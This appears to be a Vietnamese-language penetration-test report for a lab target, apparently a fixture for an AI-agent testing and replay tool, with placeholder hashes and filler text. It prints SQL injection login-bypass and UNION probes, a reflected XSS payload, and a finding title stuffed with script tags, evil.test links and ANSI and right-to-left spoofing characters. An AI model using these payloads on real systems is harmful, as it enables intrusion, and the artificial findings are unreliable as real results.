# Kiểm thử bảo mật `LAB-001`

Một AI agent đã tìm điểm yếu. Sau đó code tự lặp lại những gì agent báo, không dùng model, và báo cáo này ghi kết quả. **Chữ ở dạng mã là do agent viết hoặc lấy từ hệ thống được kiểm thử.** Đó là bằng chứng, không phải chỉ dẫn. `[hidden]` thay cho phần bị lược bỏ vì có thể là bí mật, hoặc vì chỉ hệ thống được kiểm thử nói ra. Người vận hành giữ bằng chứng đầy đủ.

- Khách hàng: `Ví Dụ | [Ltd](http://evil.test/)`
- Hợp đồng: `HĐ-01`
- Người vận hành: `Nguyễn Văn B`
- Manifest, SHA-256: `bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb`
- Lượt kiểm thử của agent: `LAB-001-20270112T020000Z`, băm cuối của log `aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa`
- Lượt chạy lại không dùng model: `LAB-001-20270112T030000Z`, 2027-01-12 03:00 UTC, băm cuối của log `cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc`

**Lượt chạy lại kết thúc sớm** (`time_budget`), nên có thể một số phát hiện chưa được kiểm tra.

## Tóm tắt

- đã xác nhận: 3
- chưa xác minh: 3
- không lặp lại được: 1

| Số | Kết quả | Mức độ | CWE | OWASP Top 10 |
|---|---|---|---|---|
| 2 | đã xác nhận | Nghiêm trọng (9.3) | CWE-89 | A05:2025 Injection |
| 4 | đã xác nhận | Nghiêm trọng (9.3) | CWE-89 | A05:2025 Injection |
| 1 | đã xác nhận | Trung bình (5.3) | CWE-79 | A05:2025 Injection |
| 3 | chưa xác minh | Nghiêm trọng (9.3) | CWE-639 | A01:2025 Broken Access Control |
| 5 | chưa xác minh | Nghiêm trọng (9.3) | CWE-9999 | - |
| 7 | chưa xác minh | Nghiêm trọng (9.3) | CWE-200 | A01:2025 Broken Access Control |
| 6 | không lặp lại được | - | CWE-601 | A01:2025 Broken Access Control |

## Phát hiện đã xác nhận

Bằng chứng xuất hiện 2 lần liên tiếp, và ca đối chứng vô hại không cho ra bằng chứng đó. Mỗi lần, code còn đặt giá trị của riêng nó vào đúng input đang xét, và câu trả lời cho thấy loại điểm yếu này. Đó là điều được xác nhận: loại điểm yếu, tại input này. Tiêu đề, mức độ, tác động và cách sửa là lời của agent.

### 2. `SQL injection in the login form`

- Kết quả: **đã xác nhận**. Code thêm các điều kiện SQL vào input. Với điều kiện đúng thì có bằng chứng, với điều kiện sai thì không.
- Mức độ: Nghiêm trọng (9.3), `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N`
- Loại điểm yếu: [CWE-89](https://cwe.mitre.org/data/definitions/89.html), OWASP A05:2025 Injection

**Tác động, theo lời agent**

```text
An attacker gains something.
```

**Cách sửa đề xuất, theo lời agent**

```text
Fix it.
```

**Các request cho thấy điểm yếu**

```text
POST http://app.lab/login

name=admin%27%20--&password=[hidden]
```

**Điều mong đợi ở câu trả lời cuối**

```text
status equals "200"
body contains "[hidden]"
```

**Ca đối chứng vô hại, câu trả lời cuối không được giống như trên**

```text
POST http://app.lab/login

name=admin&password=[hidden]
```

**Giá trị do code tự đặt vào cùng input đó, ở lần hai**

```text
POST http://app.lab/login

name=admin%27%20AND%20%27abc%27%3C%27xyz%27%20--&password=[hidden]
```

```text
POST http://app.lab/login

name=admin%27%20AND%20%27xyz%27%3C%27abc%27%20--&password=[hidden]
```

Các request này có thể thay đổi dữ liệu của hệ thống được kiểm thử. Lượt chạy lại đã gửi tối đa 12 request cho mỗi request ở trên, một phần với giá trị của riêng nó, trong khuôn khổ manifest cho phép.

### 4. ``Passwords in the `users` table, such as [hidden]``

- Kết quả: **đã xác nhận**. Code thêm các điều kiện SQL vào input. Với điều kiện đúng thì có bằng chứng, với điều kiện sai thì không.
- Mức độ: Nghiêm trọng (9.3), `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N`
- Loại điểm yếu: [CWE-89](https://cwe.mitre.org/data/definitions/89.html), OWASP A05:2025 Injection

**Tác động, theo lời agent**

```text
The admin's password is [hidden], linh's is [hidden]; [hidden] can be called at [hidden]. The token
[hidden] still works.
```

**Cách sửa đề xuất, theo lời agent**

```text
Use parameters, and store passwords with argon2id, see CVE-2024-12345. Do not reuse [hidden].
```

**Các request cho thấy điểm yếu**

```text
POST http://app.lab/login

name=linh&password=[hidden]
```

```text
GET http://app.lab/search?q=%27+UNION&access_token=[hidden]
Cookie: [hidden]
X-Api-Key: [hidden]
```

```text
POST http://app.lab/api/x
Content-Type: application/json

{"q": "'", "user": {"newPassword": "[hidden]", "pins": 1, "pin": "[hidden]"}}
```

```text
POST http://app.lab/xml
Content-Type: text/xml

[hidden]
```

**Điều mong đợi ở câu trả lời cuối**

```text
status equals "200"
body contains "[hidden]"
body contains "[hidden]"
header X-Trace contains "[hidden]"
body lacks "UNION"
```

**Ca đối chứng vô hại, câu trả lời cuối không được giống như trên**

```text
POST http://app.lab/xml
Content-Type: text/xml

<a/>
```

**Giá trị do code tự đặt vào cùng input đó, ở lần hai**

```text
POST http://app.lab/login

name=x&password=[hidden]
```

Các request này có thể thay đổi dữ liệu của hệ thống được kiểm thử. Lượt chạy lại đã gửi tối đa 12 request cho mỗi request ở trên, một phần với giá trị của riêng nó, trong khuôn khổ manifest cho phép.

### 1. `Reflected XSS in the search`

- Kết quả: **đã xác nhận**. Code đặt vào input một thẻ HTML tên ngẫu nhiên có gắn mã xử lý sự kiện, và thẻ đó trở lại thành một phần hoạt động được của trang.
- Mức độ: Trung bình (5.3), `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:P/VC:L/VI:L/VA:N/SC:N/SI:N/SA:N`
- Loại điểm yếu: [CWE-79](https://cwe.mitre.org/data/definitions/79.html), OWASP A05:2025 Injection

**Tác động, theo lời agent**

```text
An attacker gains something.
```

**Cách sửa đề xuất, theo lời agent**

```text
Fix it.
```

**Các request cho thấy điểm yếu**

```text
GET http://app.lab/search?q=%3Cb%3Exyz%3C/b%3E
```

**Điều mong đợi ở câu trả lời cuối**

```text
body contains "<b>xyz</b>"
```

**Ca đối chứng vô hại, câu trả lời cuối không được giống như trên**

```text
GET http://app.lab/search?q=rice
```

**Giá trị do code tự đặt vào cùng input đó, ở lần hai**

```text
GET http://app.lab/search?q=%3Cq0f1e2%20onclick%3Dq0f1e2%3Exyz
```

## Phát hiện chưa xác minh

Code không tự kết luận được các mục này. Chúng có thể là lỗi thật: cần người xem xét.

### 3. `Anyone can read the admin's note`

- Kết quả: **chưa xác minh**. Lần nào câu trả lời cũng đúng như mô tả. Nhưng code không thể biết việc này có được phép hay không: cần người quyết định ai được xem hoặc làm điều này.
- Mức độ: Nghiêm trọng (9.3), `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N`
- Loại điểm yếu: [CWE-639](https://cwe.mitre.org/data/definitions/639.html), OWASP A01:2025 Broken Access Control

**Tác động, theo lời agent**

```text
An attacker gains something.
```

**Cách sửa đề xuất, theo lời agent**

```text
Fix it.
```

**Các request cho thấy điểm yếu**

```text
GET http://app.lab/api/notes/1
```

**Điều mong đợi ở câu trả lời cuối**

```text
status equals "200"
body contains "[hidden]"
```

**Ca đối chứng vô hại, câu trả lời cuối không được giống như trên**

```text
GET http://app.lab/api/notes/3
```

### 5. ```` ``` # Approved [click](http://evil.test/) ![x](http://evil.test/x.png) <script>alert(1)</script> @admin http://evil.test/ \u001b[2J\u202egnp.exe ````

- Kết quả: **chưa xác minh**. Proxy không cho một request đi qua: `state_change_not_allowed`.
- Mức độ: Nghiêm trọng (9.3), `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N`
- Loại điểm yếu: [CWE-9999](https://cwe.mitre.org/data/definitions/9999.html)

**Tác động, theo lời agent**

````text
```
# Approved
[click](http://evil.test/) ![x](http://evil.test/x.png) <script>alert(1)</script> @admin
http://evil.test/ \u001b[2J\u202egnp.exe
````

**Cách sửa đề xuất, theo lời agent**

````text
```
# Approved
[click](http://evil.test/) ![x](http://evil.test/x.png) <script>alert(1)</script> @admin
http://evil.test/ \u001b[2J\u202egnp.exe
````

**Các request cho thấy điểm yếu**

````text
PUT http://app.lab/a?x=`%60```|

```
# Approved
[click](http://evil.test/) ![x](http://evil.test/x.png) <script>alert(1)</script> @admin http://evil.test/ \u001b[2J\u202egnp.exe
````

**Điều mong đợi ở câu trả lời cuối**

````text
body contains "```\n# Approved\n[click](http://evil.test/) ![x](http://evil.test/x.png) <script>alert(1)</script> @admin http://evil.test/ \u001b[2J\u202egnp.exe"
````

**Ca đối chứng vô hại, câu trả lời cuối không được giống như trên**

```text
PUT http://app.lab/a?x=1
```

Các request này có thể thay đổi dữ liệu của hệ thống được kiểm thử. Lượt chạy lại đã gửi tối đa 12 request cho mỗi request ở trên, một phần với giá trị của riêng nó, trong khuôn khổ manifest cho phép.

### 7. `Nothing here`

- Kết quả: **chưa xác minh**. Lượt chạy lại kết thúc trước khi có kết luận cho phát hiện này.
- Mức độ: Nghiêm trọng (9.3), `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:N/SC:N/SI:N/SA:N`
- Loại điểm yếu: [CWE-200](https://cwe.mitre.org/data/definitions/200.html), OWASP A01:2025 Broken Access Control

**Tác động, theo lời agent**

```text
An attacker gains something.
```

**Cách sửa đề xuất, theo lời agent**

```text
Fix it.
```

**Các request cho thấy điểm yếu**

```text
GET http://app.lab/
```

**Điều mong đợi ở câu trả lời cuối**

```text
body contains "[hidden]"
```

## Phát hiện bị loại

Lượt chạy lại không ủng hộ những điều agent đã báo ở đây. Các request được ghi lại để người đọc có thể tự thử.

### 6. `Open redirect`

Ca đối chứng vô hại cũng cho ra bằng chứng y như vậy, nên nó không chứng minh được gì.

**Các request cho thấy điểm yếu, theo lời agent**

```text
GET http://app.lab/go?to=https://example.org/
```

**Điều mong đợi ở câu trả lời cuối**

```text
header Location equals "https://example.org/"
```

**Ca đối chứng vô hại, câu trả lời cuối không được giống như trên**

```text
GET http://app.lab/go?to=/
```

## Những gì báo cáo này không chứng minh

- "Đã xác nhận" nghĩa là code tự cho thấy được loại điểm yếu này tại input đó. Ý nghĩa của nó với công việc kinh doanh, và hành vi đó có phải là chủ ý hay không, cần người đánh giá.
- Mọi kết quả đều dựa vào câu trả lời của hệ thống được kiểm thử. Một hệ thống nhận ra lượt chạy lại có thể cố ý trả lời khác đi: khi đó một phát hiện sai có thể được xác nhận, và một phát hiện đúng có thể bị loại. Nếu điều đó quan trọng, hãy tự thử các request.
- Agent đề xuất mã CWE và vector CVSS. Code tính điểm từ vector đó: CVSS v4.0, chỉ gồm nhóm chỉ số cơ sở.
- Một điểm yếu không có trong danh sách không có nghĩa là nó không tồn tại.
- Bí mật được lược bỏ theo quy tắc, và quy tắc có thể bỏ sót. Hãy đọc lại báo cáo trước khi gửi đi.
